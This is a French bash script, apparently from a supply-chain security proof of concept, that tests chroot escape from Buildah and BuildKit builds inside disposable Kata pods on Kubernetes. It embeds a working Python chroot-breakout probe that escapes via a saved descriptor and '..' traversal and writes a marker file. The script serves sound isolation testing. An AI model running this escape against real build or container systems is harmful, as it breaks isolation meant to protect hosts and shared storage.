#!/usr/bin/env bash
# Buildah sous Kata, suite : sortie du chroot depuis une étape RUN. Sonde evasion.py (python3 de l'image du
# constructeur rpm, prise comme base du RUN) : technique classique d'un root qui a SYS_CHROOT (chroot dans un
# sous-dossier en gardant un descripteur de l'ancienne racine, remontée par « .. », chroot sur « . »), puis tentative
# d'écrire un fichier témoin dans /w (dossier du pod : stockage de podman et sorties) ou /bk (racine de BuildKit).
# Le pod cherche ensuite le témoin dans son propre volume : c'est ce relevé qui fait foi, pas le message de la sonde.
# Témoin positif dans e1-root : la même sonde lancée par le pod sous un chroot simple (commande chroot), dont elle doit
# sortir et écrire dans /w. Prédictions : README.md, section « Sortie du chroot ». Demande du propriétaire : « Oui, essaie ».
#
# Trois pods Kata dans builds, pods d'essai jetables :
#   e0-privilegie : podman build en oci puis en chroot, pod privilégié ;
#   e1-root       : témoin positif, puis chroot direct et chroot en userns sous unshare --net, root sans privilège ;
#   e2-buildkit   : BuildKit comme construire-image (référence de la voie A).
# Aucun hôte extérieur ; rien n'est signé ni publié ; les pods sont supprimés.
#
# Usage (racine du dépôt) : poc/benchmarks/buildah-kata/essai-evasion.sh
set -uo pipefail
export LC_ALL=C
export KUBECONFIG=$HOME/.kube/supply-chain-poc.yaml

here=$(cd "$(dirname "$0")" && pwd)
R=$here/resultats
T=$HOME/.cache/supply-chain-poc/buildah-kata
mkdir -p "$R" "$T"
J=$R/passage-evasion.log
NS=builds
REG=sc-stockage.poc.test:5000
MOCK=$REG/builds/builders/mock-rocky9@sha256:70f8c41245321494bb48ebc423514c72659dfb0f6cbeb8f6d797a41ebaf472ae   # construire-rpm.m1b.signee.yaml ; aussi base du RUN (python3)
BUILDKIT=$REG/amont/moby/buildkit@sha256:ace6811c21334fa502644b9711e0ea48e8539c5c2a843c2325dfb7b987ab260b      # construire-image.signee.yaml
BASE=$MOCK
S=$HOME/.cache/supply-chain-poc/08/secrets
P=$HOME/.cache/supply-chain-poc/08/pki
GRAF=https://192.168.161.13:3001
ETIQUETTE=essai-buildah-kata-evasion

masque() { sed -u -e "s#$HOME#~#g" -E -e 's#[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Za-z]{2,}#[adresse masquée]#g'; }
exec > >(masque | tee -a "$J") 2>&1

EVASION='import os, sys
k = sys.argv[1]
def dire(m):
    print("EVASION %s %s" % (k, m), flush=True)
avant = sorted(os.listdir("/"))
dire("racine avant : %s" % avant)
try:
    os.makedirs("/tmp/ev", exist_ok=True)
    fd = os.open("/", os.O_RDONLY)
    os.chroot("/tmp/ev")
    os.fchdir(fd)
    for _ in range(64):
        os.chdir("..")
    os.chroot(".")
    apres = sorted(os.listdir("/"))
    dire("chroot fait ; racine après : %s ; changée : %s" % (apres, "oui" if apres != avant else "non"))
except Exception as e:
    dire("échec de la technique : %r" % (e,))
for d in ("w", "bk"):
    if os.path.isdir("/" + d):
        try:
            with open("/%s/sonde-evasion-%s" % (d, k), "w") as f:
                f.write("x")
            dire("écriture dans /%s : faite (le pod dira si c est son volume)" % d)
        except Exception as e:
            dire("écriture dans /%s : refusée %r" % (d, e))
    else:
        dire("/%s : absent" % d)'

CONTAINERFILE='ARG BASE
FROM ${BASE}
ARG ETIQ
COPY evasion.py /evasion.py
RUN python3 -I /evasion.py "$ETIQ"'

# construire-b.sh <etiquette> <isolation> : G et PRE dans l'environnement.
CONSTRUIRE_B='k=$1; i=$2
rm -f /w/sonde-evasion-$k
$PRE podman $G build --no-cache --isolation=$i --pull=never --build-arg BASE="$BASE" --build-arg ETIQ=$k -t localhost/e:$(echo $k | tr A-Z a-z) -f /w/ctx/Containerfile /w/ctx > /w/b-$k.out 2>&1; b=$?
echo "RESULTAT [$k] build isolation=$i code=$b"
grep "^EVASION" /w/b-$k.out | sed "s/^/  /"
[ $b = 0 ] || tail -n 8 /w/b-$k.out | sed "s/^/  | /"
[ -e /w/sonde-evasion-$k ] && echo "RESULTAT [$k] témoin dans le /w du pod : PRÉSENT (sortie réussie)" || echo "RESULTAT [$k] témoin dans le /w du pod : absent"
podman $G rmi -f localhost/e:$(echo $k | tr A-Z a-z) > /dev/null 2>&1; podman $G image prune -f > /dev/null 2>&1'

USERNS_B='export G="--root /w/u-c --runroot /w/u-run --storage-driver overlay --cgroup-manager cgroupfs --events-backend file" PRE="unshare --net"
podman $G pull -q "$BASE" > /w/u-pull.out 2>&1 || { echo "KO pull userns"; tail -n 5 /w/u-pull.out; exit 0; }
bash /w/construire-b.sh U-chroot chroot'

MESURE_B='set -u
echo "debut $(date -u +%H:%M:%S)"
grep -E "^(CapEff|NoNewPrivs|Seccomp):" /proc/self/status
c=/etc/containers/certs.d/sc-stockage.poc.test:5000
mkdir -p "$c" /w/ctx && cp /ca/ca.crt "$c/ca.crt"
printf "%s\n" "$EVASION" > /w/ctx/evasion.py
printf "%s\n" "$CONTAINERFILE" > /w/ctx/Containerfile
printf "%s\n" "$CONSTRUIRE_B" > /w/construire-b.sh
printf "%s\n" "$USERNS_B" > /w/userns.sh
echo "espace /w : $(df -m /w | awk "NR == 2 {print \$3 \" Mo utilisés sur \" \$2}")"
if [ "$TEMOIN" = 1 ]; then
  # Témoin positif : racine de l image extraite dans /w/rootfs, sonde lancée par le pod sous la commande chroot.
  g="--root /w/t-c --runroot /w/t-run --storage-driver vfs --cgroup-manager cgroupfs --events-backend file"
  podman $g pull -q "$BASE" > /w/t.out 2>&1 && cid=$(podman $g create "$BASE" true 2>> /w/t.out) && mkdir -p /w/rootfs \
    && podman $g export "$cid" 2>> /w/t.out | tar -xf - -C /w/rootfs && cp /w/ctx/evasion.py /w/rootfs/evasion.py \
    && { podman $g system reset --force > /dev/null 2>&1; rm -rf /w/t-c /w/t-run; } \
    || { echo "KO préparation du témoin"; tail -n 5 /w/t.out; }
  rm -f /w/sonde-evasion-temoin
  chroot /w/rootfs /usr/bin/python3 -I /evasion.py temoin 2>&1 | sed "s/^/  /"
  [ -e /w/sonde-evasion-temoin ] && echo "RESULTAT [temoin] témoin dans le /w du pod : PRÉSENT (sortie réussie)" || echo "RESULTAT [temoin] témoin dans le /w du pod : absent"
  rm -rf /w/rootfs
fi
export G="--root /w/d-c --runroot /w/d-run --storage-driver overlay --cgroup-manager cgroupfs --events-backend file" PRE=""
podman $G pull -q "$BASE" > /w/d-pull.out 2>&1 || { echo "KO pull"; tail -n 5 /w/d-pull.out; }
for i in $ISOS; do bash /w/construire-b.sh D-$i $i; done
podman $G system reset --force > /dev/null 2>&1; rm -rf /w/d-c /w/d-run
if [ "$USERNS" = 1 ]; then
  mkfifo -m 0644 /w/go
  unshare --user --mount bash -c "read x < /w/go; exec bash /w/userns.sh" &
  p=$!
  moi=$(readlink /proc/self/ns/user)
  for k in $(seq 50); do [ "$(readlink /proc/$p/ns/user 2>/dev/null)" != "$moi" ] && break; sleep 0.1; done
  if [ "$(readlink /proc/$p/ns/user 2>/dev/null)" != "$moi" ] && kill -0 $p 2>/dev/null; then
    /usr/bin/printf "0 0 1\n1 100000 65536\n" > /proc/$p/uid_map; u=$?
    /usr/bin/printf "0 0 1\n1 100000 65536\n" > /proc/$p/gid_map; v=$?
    echo "RESULTAT [userns] correspondances uid_map code=$u gid_map code=$v"
    echo > /w/go
    wait $p; echo "RESULTAT [userns] code=$?"
  else
    wait $p; echo "RESULTAT [userns] unshare code=$? (aucun nouvel espace utilisateur)"
  fi
fi
echo "fin $(date -u +%H:%M:%S)"'

MESURE_K='set -u
echo "debut $(date -u +%H:%M:%S)"
grep -E "^(CapEff|NoNewPrivs|Seccomp):" /proc/self/status
mkdir -p /w/ctx /tmp/run /etc/buildkit
printf "%s\n" "$EVASION" > /w/ctx/evasion.py
printf "%s\n" "$CONTAINERFILE" > /w/ctx/Containerfile
printf "[registry.\"sc-stockage.poc.test:5000\"]\n  ca = [\"/ca/ca.crt\"]\n" > /etc/buildkit/buildkitd.toml
buildkitd --config /etc/buildkit/buildkitd.toml --oci-worker-snapshotter=native --addr unix:///tmp/run/bk.sock --root /bk > /tmp/bkd.log 2>&1 &
k=$!
for _ in $(seq 30); do buildctl --addr unix:///tmp/run/bk.sock debug workers > /dev/null 2>&1 && break; sleep 1; done
rm -f /bk/sonde-evasion-K /w/sonde-evasion-K
buildctl --addr unix:///tmp/run/bk.sock build --frontend dockerfile.v0 --no-cache --progress=plain \
  --local context=/w/ctx --local dockerfile=/w/ctx --opt filename=Containerfile \
  --opt build-arg:BASE="$BASE" --opt build-arg:ETIQ=K > /w/b-K.out 2>&1; b=$?
echo "RESULTAT [K] build buildkit code=$b"
grep "EVASION" /w/b-K.out | grep -v "evasion.py" | sed "s/^/  /"
[ $b = 0 ] || { tail -n 8 /w/b-K.out | sed "s/^/  | /"; tail -n 5 /tmp/bkd.log | sed "s/^/  bkd | /"; }
for d in w bk; do [ -e /$d/sonde-evasion-K ] && echo "RESULTAT [K] témoin dans /$d du pod : PRÉSENT (sortie réussie)" || echo "RESULTAT [K] témoin dans /$d du pod : absent"; done
kill $k 2> /dev/null; wait $k 2> /dev/null
echo "fin $(date -u +%H:%M:%S)"'

pod_json() { # nom image contexte-json script shell userns isolations temoin
  jq -n --arg n "$1" --arg i "$2" --argjson sc "$3" --arg s "$4" --arg sh "$5" --arg u "$6" --arg isos "$7" --arg t "$8" \
    --arg e "$ETIQUETTE" --arg ev "$EVASION" --arg cf "$CONTAINERFILE" --arg cb "$CONSTRUIRE_B" --arg ub "$USERNS_B" --arg b "$BASE" '
    {apiVersion: "v1", kind: "Pod", metadata: {name: $n, namespace: "builds", labels: {"app.kubernetes.io/name": $e}},
     spec: {restartPolicy: "Never", serviceAccountName: "build", automountServiceAccountToken: false, enableServiceLinks: false,
       terminationGracePeriodSeconds: 5, runtimeClassName: "kata", nodeSelector: {zone: "build"},
       tolerations: [{key: "zone", operator: "Equal", value: "build", effect: "NoSchedule"}],
       volumes: [{name: "w", emptyDir: {medium: "Memory", sizeLimit: "3Gi"}}, {name: "bk", emptyDir: {medium: "Memory", sizeLimit: "2Gi"}},
                 {name: "ca", configMap: {name: "ca-poc"}}],
       containers: [{name: "essai", image: $i, command: [$sh, "-c", $s],
         env: [{name: "BASE", value: $b}, {name: "EVASION", value: $ev}, {name: "CONTAINERFILE", value: $cf},
               {name: "CONSTRUIRE_B", value: $cb}, {name: "USERNS_B", value: $ub}, {name: "USERNS", value: $u},
               {name: "ISOS", value: $isos}, {name: "TEMOIN", value: $t}],
         securityContext: $sc,
         volumeMounts: [{name: "w", mountPath: "/w"}, {name: "bk", mountPath: "/bk"}, {name: "ca", mountPath: "/ca", readOnly: true}],
         resources: {requests: {cpu: "100m", memory: "256Mi"}, limits: {cpu: "2", memory: "5Gi"}}}]}}' > "$T/$1.json"
}

ROOT='{"runAsUser":0,"runAsGroup":0,"runAsNonRoot":false'
PRIV="$ROOT,\"privileged\":true,\"allowPrivilegeEscalation\":true}"
NONPRIV="$ROOT,\"privileged\":false,\"allowPrivilegeEscalation\":true}"
pod_json e1-root "$MOCK" "$NONPRIV" "$MESURE_B" bash 1 "chroot" 1
pod_json e0-privilegie "$MOCK" "$PRIV" "$MESURE_B" bash 0 "oci chroot" 0
pod_json e2-buildkit "$BUILDKIT" "$PRIV" "$MESURE_K" sh 0 "" 0
PODS=(e1-root e0-privilegie e2-buildkit)

actifs() { kubectl get pipelineruns -n $NS -o json | jq '[.items[] | select(.status.completionTime == null)] | length'; }

echo "=== passage du $(date -u +%FT%TZ)"
for p in "${PODS[@]}"; do
  if kubectl create --dry-run=server -f "$T/$p.json" > "$T/$p.dryrun" 2>&1; then echo "OK   admission (dry-run) $p"
  else echo "KO   admission (dry-run) $p : $(tail -n 2 "$T/$p.dryrun" | tr '\n' ' ')"; fi
done
for p in "${PODS[@]}"; do
  n=$(actifs)
  [ "$n" = 0 ] || { echo "KO   $n PipelineRun(s) actif(s) dans builds avant $p : arrêt"; break; }
  echo "--- $p : aucun PipelineRun actif ; image $(jq -r '.spec.containers[0].image' "$T/$p.json" | sed 's/.*@sha256:\(.\{8\}\).*/\1/') ; contexte $(jq -c '.spec.containers[0].securityContext' "$T/$p.json")"
  kubectl delete pod -n $NS "$p" --ignore-not-found --wait=true > /dev/null
  d=$(date -u +%T)
  kubectl create -f "$T/$p.json" > /dev/null 2>"$T/$p.create" || { echo "KO   création de $p : $(tr '\n' ' ' < "$T/$p.create")"; continue; }
  ph=""; att=""
  for k in $(seq 450); do
    ph=$(kubectl get pod -n $NS "$p" -o jsonpath='{.status.phase}')
    case "$ph" in Succeeded|Failed) break ;; esac
    att=$(kubectl get pod -n $NS "$p" -o jsonpath='{.status.containerStatuses[0].state.waiting.reason}')
    case "$att" in ErrImagePull|ImagePullBackOff|CreateContainerError|CreateContainerConfigError|RunContainerError) break ;; esac
    sleep 2
  done
  echo "$p : phase $ph${att:+, attente $att}, début $d, fin $(date -u +%T)"
  kubectl logs -n $NS "$p" > "$R/$p.log" 2>&1
  sed 's/^/     /' "$R/$p.log"
  kubectl delete pod -n $NS "$p" --ignore-not-found --wait=false > /dev/null
  if [ "$p" = e1-root ] && ! grep -q 'RESULTAT \[temoin\] témoin dans le /w du pod : PRÉSENT' "$R/$p.log"; then
    echo "KO   le témoin positif n'est pas sorti du chroot simple : la sonde ne prouve rien, arrêt"; break
  fi
done

sleep 60
t=$(date -u +%s)000
q='sum(count_over_time({espace="builds", pod=~"e[0-2]-.*"}[1h]))'
body=$(jq -nc --arg q "$q" --arg t "$t" '{from:$t,to:$t,queries:[{refId:"A",datasource:{uid:"loki"},expr:$q,queryType:"instant",maxLines:1}]}')
l=$(printf 'user = "auditeur:%s"\n' "$(cat "$S/grafana-auditeur.password")" \
  | curl -sS -K - --max-time 30 --cacert "$P/ca-poc.crt" -H 'Content-Type: application/json' -X POST "$GRAF/api/ds/query" -d "$body" 2>/dev/null \
  | jq -r '[.results.A.frames[]?.data.values[1][0]?] | map(select(. != null)) | if length == 0 then "0" else (add | tostring) end' 2>/dev/null || echo illisible)
echo "Loki : $l lignes des pods e0 à e2 dans builds sur la dernière heure ; journaux locaux : $(cat "$R"/e[0-2]-*.log 2>/dev/null | wc -l) lignes"
echo "=== fin du passage $(date -u +%FT%TZ)"
